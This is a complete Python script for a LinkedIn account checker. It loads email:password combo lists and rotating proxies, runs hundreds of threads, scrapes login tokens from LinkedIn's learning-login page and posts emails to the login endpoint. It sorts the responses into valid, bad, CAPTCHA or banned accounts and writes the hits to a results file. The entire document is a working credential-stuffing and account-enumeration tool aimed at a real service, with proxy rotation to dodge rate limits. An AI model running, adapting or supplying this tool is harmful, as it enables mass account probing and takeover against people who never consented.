import time
import urllib.parse
import requests
import os
import threading
from queue import Queue, Empty
import sys
import random
import re
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from concurrent.futures import ThreadPoolExecutor

# --- Configuration ---
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
COMBO_FILE = os.path.join(SCRIPT_DIR, 'emails.txt')
PROXY_FILE = os.path.join(SCRIPT_DIR, 'proxy.txt')
DEFAULT_THREADS = 500
DEFAULT_PROXY_TYPE = 'http'

INITIAL_URL = 'https://www.linkedin.com/learning-login?appToken=QBEwGmQEm3%2BQT2sriXhSNoGfcviCFn55PeOhmd8tUHw%3D&authUUID=TKqcxoZrRfyKUW1hsDnRFw%3D%3D&redirect=lilearning%3A%2F%2Fwww.linkedin.com%2Flearning%2Fllfe-callback&source=learning-ios_2024.0229.1519'
LOGIN_URL = 'https://www.linkedin.com/learning-login/'
REQUEST_TIMEOUT = 30
MAX_RETRIES = 30
RETRY_BACKOFF_BASE = 0.5
RETRY_BACKOFF_MAX = 10.0

BASE_HEADERS = {
    'Sec-Ch-Ua': '"Chromium";v="123", "Not:A-Brand";v="8"',
    'Sec-Ch-Ua-Mobile': '?0',
    'Sec-Ch-Ua-Platform': '"Windows"',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.58 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'Accept-Encoding': 'gzip, deflate, br',
    'Accept-Language': 'en-US,en;q=0.9',
    'Priority': 'u=0, i',
}

print_buffer = Queue()
file_buffer = Queue()
print_lock = threading.Lock()
file_lock = threading.Lock()

# --- Functions ---

LOG_FILES = {
    'hit': 'Results/Linkedin.com Valid.txt',
    'retry': 'Results/Retries.txt',
    'max_retry': 'Results/Max_Retries.txt',
    'format_error': 'Results/Format_Error.txt',
    'log': 'Results/Debug_Log.txt',
}


def safe_print(*args, flush=False):
    """Safely print messages to the console."""
    message = ' '.join(map(str, args))
    print_buffer.put(message)
    if flush:
        flush_print_buffer()


def flush_print_buffer():
    """Flush the print buffer to the console, clearing the stats line first."""
    with print_lock:
        messages = []
        while True:
            try:
                messages.append(print_buffer.get_nowait())
            except Exception:
                break
        if messages:
            # Clear current stats line, print messages, leave room for stats to redraw
            sys.stdout.write('\r\x1b[2K')
            print('\n'.join(messages), flush=True)


def log_to_file(action, data):
    """Queue a timestamped log entry for file writing."""
    timestamp = time.strftime('%Y-%m-%d %H:%M:%S')
    file_buffer.put((action, f"[{timestamp}] {data}"))


def file_writer():
    """Write data from the file buffer to respective files."""
    os.makedirs('Results', exist_ok=True)
    while True:
        # Block on the first item
        first = file_buffer.get()
        batch = [first]
        file_buffer.task_done()
        # Drain up to 49 more without blocking
        for _ in range(49):
            try:
                batch.append(file_buffer.get_nowait())
                file_buffer.task_done()
            except Exception:
                break

        # Group by action to minimize file open/close
        grouped = {}
        for action, data in batch:
            grouped.setdefault(action, []).append(data)

        with file_lock:
            for action, lines in grouped.items():
                filepath = LOG_FILES.get(action)
                if not filepath:
                    continue
                try:
                    with open(filepath, 'a', encoding='utf-8') as f:
                        f.write('\n'.join(lines) + '\n')
                except Exception as e:
                    safe_print(f"Error writing to {filepath}: {e}", flush=True)


def parse_lr(source, left, right):
    """Parse a string between two other strings."""
    pattern = re.escape(left) + '(.*?)' + re.escape(right)
    match = re.search(pattern, source, re.DOTALL)
    if match:
        return match.group(1)
    return ''


class LinkedInChecker:
    """A class to check LinkedIn accounts."""

    def __init__(self):
        """Initialize the LinkedInChecker."""
        self.combo_list = []
        self.proxy_list = []
        self.use_proxies = False
        self.proxytype = DEFAULT_PROXY_TYPE
        self.bad = 0
        self.hit = 0
        self.retry = 0
        self.max_retry = 0
        self.total_checker = 0
        self.valid_checks = 0
        self.unknown = 0
        self.cpm = 0
        self.progress = 0
        self.lock = threading.Lock()
        self.processed_accounts = set()
        self.total_accounts = 0
        self.start_time = 0
        self.threads = DEFAULT_THREADS

        self.load_combo()
        self.total_accounts = len(self.combo_list)
        self.load_proxy()

        self.account_queue = Queue()
        for account_info in self.combo_list:
            self.account_queue.put(account_info)

        # Auto-adjust threads to not exceed combo count
        self.threads = min(self.threads, self.total_accounts) if self.total_accounts > 0 else 1

        self.clear()
        self.start_time = time.time()
        os.makedirs('Results', exist_ok=True)

        safe_print(f"[*] Combos: {self.total_accounts} | Proxies: {len(self.proxy_list)} | Threads: {self.threads}", flush=True)

        threading.Thread(target=self.flush_print_buffer_periodically, daemon=True).start()
        threading.Thread(target=self.cpm_counter, daemon=True).start()
        threading.Thread(target=self.progress_counter, daemon=True).start()
        threading.Thread(target=file_writer, daemon=True).start()

    def flush_print_buffer_periodically(self):
        """Periodically flush the print buffer."""
        while True:
            flush_print_buffer()
            time.sleep(1)

    def cpm_counter(self):
        """Calculate and update checks per minute."""
        while True:
            previous = self.total_checker
            time.sleep(4)
            after = self.total_checker
            with self.lock:
                self.cpm = (after - previous) * 15

    def progress_counter(self):
        """Calculate and update the progress."""
        while True:
            with self.lock:
                if self.total_accounts > 0:
                    self.progress = (self.valid_checks / self.total_accounts) * 100
                else:
                    self.progress = 0
            time.sleep(0.5)

    def load_combo(self):
        """Auto-load combo list from COMBO_FILE."""
        if not os.path.isfile(COMBO_FILE):
            safe_print(f"[!] Combo file not found: {COMBO_FILE}", flush=True)
            sys.exit(1)
        try:
            with open(COMBO_FILE, 'r', encoding='utf-8', errors='ignore') as f:
                self.combo_list = [line.strip() for line in f if line.strip()]
            if not self.combo_list:
                safe_print(f"[!] Combo file is empty: {COMBO_FILE}", flush=True)
                sys.exit(1)
            safe_print(f"[+] Loaded Combos: {len(self.combo_list)} from {COMBO_FILE}", flush=True)
        except Exception as e:
            safe_print(f"[!] Error loading combos: {e}", flush=True)
            sys.exit(1)

    def load_proxy(self):
        """Auto-load proxies from PROXY_FILE if it exists."""
        if not os.path.isfile(PROXY_FILE):
            safe_print(f"[*] No proxy file found at {PROXY_FILE}, running without proxies.", flush=True)
            self.use_proxies = False
            return
        try:
            with open(PROXY_FILE, 'r', encoding='utf-8', errors='ignore') as f:
                self.proxy_list = [line.strip() for line in f if line.strip()]
            if not self.proxy_list:
                safe_print("[*] Proxy file is empty. Running without proxies.", flush=True)
                self.use_proxies = False
                return
            self.use_proxies = True
            self._detect_proxy_type()
            safe_print(f"[+] Loaded Proxies: {len(self.proxy_list)} ({self.proxytype}) from {PROXY_FILE}", flush=True)
        except Exception as e:
            safe_print(f"[!] Error loading proxies: {e}. Running without proxies.", flush=True)
            self.use_proxies = False

    def _detect_proxy_type(self):
        """Auto-detect proxy type from first proxy entry."""
        sample = self.proxy_list[0]
        if sample.startswith('socks5://'):
            self.proxytype = 'socks5'
        elif sample.startswith('socks4://'):
            self.proxytype = 'socks4'
        elif sample.startswith('http://') or sample.startswith('https://'):
            self.proxytype = 'http'
        else:
            # ip:port format — default to configured type
            self.proxytype = DEFAULT_PROXY_TYPE

    def _parse_proxy(self, raw_proxy):
        """Parse proxy string into a URL suitable for requests.
        Supports formats:
          - ip:port
          - user:pass@ip:port
          - http://ip:port
          - http://user:pass@ip:port
          - socks5://user:pass@ip:port
        Returns (proxy_url, proxy_type) or raises ValueError.
        """
        proxy = raw_proxy.strip()
        # Strip scheme prefix and detect type
        proxy_type = self.proxytype
        for scheme in ('socks5://', 'socks4://', 'https://', 'http://'):
            if proxy.lower().startswith(scheme):
                proxy_type = scheme.rstrip(':/')
                proxy = proxy[len(scheme):]
                break

        if '@' in proxy:
            # user:pass@ip:port — split from the LAST @ to handle @ in password
            at_idx = proxy.rfind('@')
            auth = proxy[:at_idx]
            host_port = proxy[at_idx + 1:]
            # Split auth into user:pass from the FIRST : only
            if ':' not in auth:
                raise ValueError(f"Missing password in proxy auth: {raw_proxy}")
            colon_idx = auth.index(':')
            proxy_user = auth[:colon_idx]
            proxy_pass = auth[colon_idx + 1:]
            ip, port = host_port.rsplit(':', 1)
            int(port)  # validate port is a number
            proxy_url = f"{proxy_type}://{proxy_user}:{proxy_pass}@{ip}:{port}"
        else:
            # ip:port
            ip, port = proxy.rsplit(':', 1)
            int(port)  # validate port is a number
            proxy_url = f"{proxy_type}://{ip}:{port}"

        return proxy_url

    def display_statistics(self):
        """Display live statistics in console and window title."""
        while True:
            elapsed_seconds = int(time.time() - self.start_time)
            hours = elapsed_seconds // 3600
            minutes = (elapsed_seconds % 3600) // 60
            seconds = elapsed_seconds % 60
            elapsed = f"{hours}h{minutes:02d}m{seconds:02d}s"
            with self.lock:
                stats = (
                    f"\r[\x1b[96mSTATS\x1b[0m] "
                    f"Progress: \x1b[93m{self.progress:.1f}%\x1b[0m "
                    f"({self.valid_checks}/{self.total_accounts}) | "
                    f"HIT: \x1b[92m{self.hit}\x1b[0m | "
                    f"BAD: \x1b[91m{self.bad}\x1b[0m | "
                    f"UNKNOWN: \x1b[33m{self.unknown}\x1b[0m | "
                    f"RETRY: \x1b[95m{self.retry}\x1b[0m | "
                    f"MAX_RETRY: \x1b[31m{self.max_retry}\x1b[0m | "
                    f"CPM: \x1b[94m{self.cpm}\x1b[0m | "
                    f"Time: {elapsed}"
                )
                title = (
                    f"LinkedIn VM | {self.progress:.1f}% | {self.valid_checks}/{self.total_accounts} | "
                    f"Hits: {self.hit} | Bad: {self.bad} | Retry: {self.retry} | Max_Retry: {self.max_retry} | CPM: {self.cpm}"
                )
            # Print live stats bar (overwrite same line)
            sys.stdout.write(stats + '  ')
            sys.stdout.flush()
            # Set terminal title via ANSI escape
            sys.stdout.write(f'\x1b]0;{title}\x07')
            sys.stdout.flush()
            time.sleep(0.5)

    def parse_account_info(self, account_line):
        """Parse username and password from a line."""
        if ':' not in account_line:
            # No password provided, default to "1"
            return account_line.strip(), '1'
        parts = account_line.split(':', 1)
        password = parts[1].strip()
        if not password:
            password = '1'
        return parts[0].strip(), password

    def create_session(self):
        """Create a requests session with retries."""
        session = requests.Session()
        retries = Retry(total=5, backoff_factor=0.2, status_forcelist=[429, 500, 502, 503, 504])
        adapter = HTTPAdapter(max_retries=retries)
        session.mount('http://', adapter)
        session.mount('https://', adapter)
        return session

    def _handle_retry(self, account_line, reason, attempt=0):
        """Increment retry counters, log reason, and sleep with exponential backoff."""
        with self.lock:
            self.retry += 1
            self.total_checker += 1
        log_to_file('retry', account_line)
        log_to_file('log', reason)
        delay = min(RETRY_BACKOFF_BASE * (2 ** attempt) + random.uniform(0, 0.5), RETRY_BACKOFF_MAX)
        time.sleep(delay)

    def _build_headers(self, extra=None):
        """Build request headers from BASE_HEADERS with optional overrides."""
        headers = {
            **BASE_HEADERS,
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-User': '?1',
            'Sec-Fetch-Dest': 'document',
        }
        if extra:
            headers.update(extra)
        return headers

    def check_linkedin_account(self, account_line):
        """Check a single LinkedIn account."""
        username, password = self.parse_account_info(account_line)
        if not username:
            return

        retry_count = 0
        while retry_count < MAX_RETRIES:
            session = self.create_session()
            proxies_to_use = None
            try:
                if self.use_proxies and self.proxy_list:
                    try:
                        raw_proxy = random.choice(self.proxy_list)
                        proxy_url = self._parse_proxy(raw_proxy)
                        proxies_to_use = {'http': proxy_url, 'https': proxy_url}
                    except (IndexError, ValueError):
                        self._handle_retry(account_line, f"Retry: Invalid proxy format for {username}", retry_count)
                        retry_count += 1
                        continue

                # Step 1: GET initial page for CSRF tokens
                headers = self._build_headers({
                    'Host': 'www.linkedin.com',
                    'Sec-Fetch-Site': 'none',
                    'Connection': 'close',
                })
                response = session.get(INITIAL_URL, headers=headers, timeout=REQUEST_TIMEOUT, proxies=proxies_to_use)
                response_text = response.text
                csrf_token = parse_lr(response_text, 'name="csrfToken" value="', '"')
                auth_uuid = parse_lr(response_text, 'name="authUUID" value="', '"')
                app_token = parse_lr(response_text, 'name="appToken" value="', '"')

                if '==' not in auth_uuid:
                    with self.lock:
                        self.unknown += 1
                        self.valid_checks += 1
                    log_to_file('log', f"BAN: Invalid authUUID for {username}")
                    return

                # Step 2: POST login
                content = (
                    f"csrfToken={urllib.parse.quote(csrf_token)}&email={urllib.parse.quote(username)}"
                    f"&redirect=lilearning%3A%2F%2Fwww.linkedin.com%2Flearning%2Fllfe-callback&appToken={urllib.parse.quote(app_token)}"
                    f"&authUUID={urllib.parse.quote(auth_uuid)}"
                )
                headers = self._build_headers({
                    'Cache-Control': 'max-age=0',
                    'Origin': 'https://www.linkedin.com',
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Sec-Fetch-Site': 'same-origin',
                    'Referer': INITIAL_URL,
                })
                response = session.post(
                    LOGIN_URL, data=content, headers=headers, timeout=REQUEST_TIMEOUT, proxies=proxies_to_use, allow_redirects=False
                )
                location = response.headers.get('Location', '')

                if 'email' not in location.lower():
                    self._handle_retry(account_line, f"Retry: Invalid Location for {username}", retry_count)
                    retry_count += 1
                    continue

                # Step 3: Follow redirect
                headers = self._build_headers({
                    'Cache-Control': 'max-age=0',
                    'Sec-Fetch-Site': 'same-origin',
                    'Referer': INITIAL_URL,
                })
                response = session.get(location, headers=headers, timeout=REQUEST_TIMEOUT, proxies=proxies_to_use)
                response_text = response.text
                current_url = response.url
                with self.lock:
                    self.total_checker += 1

                if 'class="signin__inline-error-text t-14 t-bold"' in response_text:
                    with self.lock:
                        self.bad += 1
                        self.valid_checks += 1
                    log_to_file('log', f"KEYCHECK Failure: Invalid credentials for {username}")
                    return
                elif any(s in current_url for s in ('fromSignIn=true', 'linkedin.com/uas/login?session_key=', 'midToken')) or 'app__change-email' in response_text:
                    with self.lock:
                        self.hit += 1
                        self.valid_checks += 1
                    capture = f"Linkedin.com Valid {username}:{password}"
                    if capture not in self.processed_accounts:
                        self.processed_accounts.add(capture)
                        log_to_file('hit', capture)
                    safe_print(f'[\x1b[92mVALID\x1b[0m] {username}:{password}')
                    return
                elif 'captchaInternalPath' in response_text:
                    self._handle_retry(account_line, f"KEYCHECK Retry: CAPTCHA required for {username}", retry_count)
                    retry_count += 1
                    continue
                else:
                    with self.lock:
                        self.bad += 1
                        self.valid_checks += 1
                    log_to_file('log', f"KEYCHECK Bad: No matching condition for {username}")
                    return
            except requests.exceptions.Timeout:
                self._handle_retry(account_line, f"Retry: Timeout for {username}", retry_count)
                retry_count += 1
            except requests.exceptions.ProxyError:
                self._handle_retry(account_line, f"Retry: Proxy error for {username}", retry_count)
                retry_count += 1
            except requests.exceptions.RequestException as e:
                self._handle_retry(account_line, f"Retry: Request failed for {username}: {e}", retry_count)
                retry_count += 1
            finally:
                session.close()

        # Max retries exceeded
        with self.lock:
            self.max_retry += 1
            self.valid_checks += 1
        log_to_file('max_retry', account_line)
        safe_print(f'[\x1b[33mMAX_RETRY\x1b[0m] {username}:{password}')

    def run(self):
        """Run the checker."""
        threading.Thread(target=self.display_statistics, daemon=True).start()
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            while not self.account_queue.empty():
                try:
                    account_line = self.account_queue.get_nowait()
                    futures.append(executor.submit(self.check_linkedin_account, account_line))
                    self.account_queue.task_done()
                except Empty:
                    break
                except Exception as e:
                    safe_print(f"Thread error: {e}", flush=True)

            for future in futures:
                try:
                    future.result()
                except Exception as e:
                    safe_print(f"Thread error: {e}", flush=True)

        flush_print_buffer()
        elapsed = int(time.time() - self.start_time)
        safe_print(
            f"\n[*] Done! Hits: {self.hit} | Bad: {self.bad} | Unknown: {self.unknown} | "
            f"Retries: {self.retry} | Max_Retries: {self.max_retry} | Time: {elapsed}s",
            flush=True
        )

    def clear(self):
        """Clear the console."""
        os.system('clear')


if __name__ == '__main__':
    checker = LinkedInChecker()
    checker.run()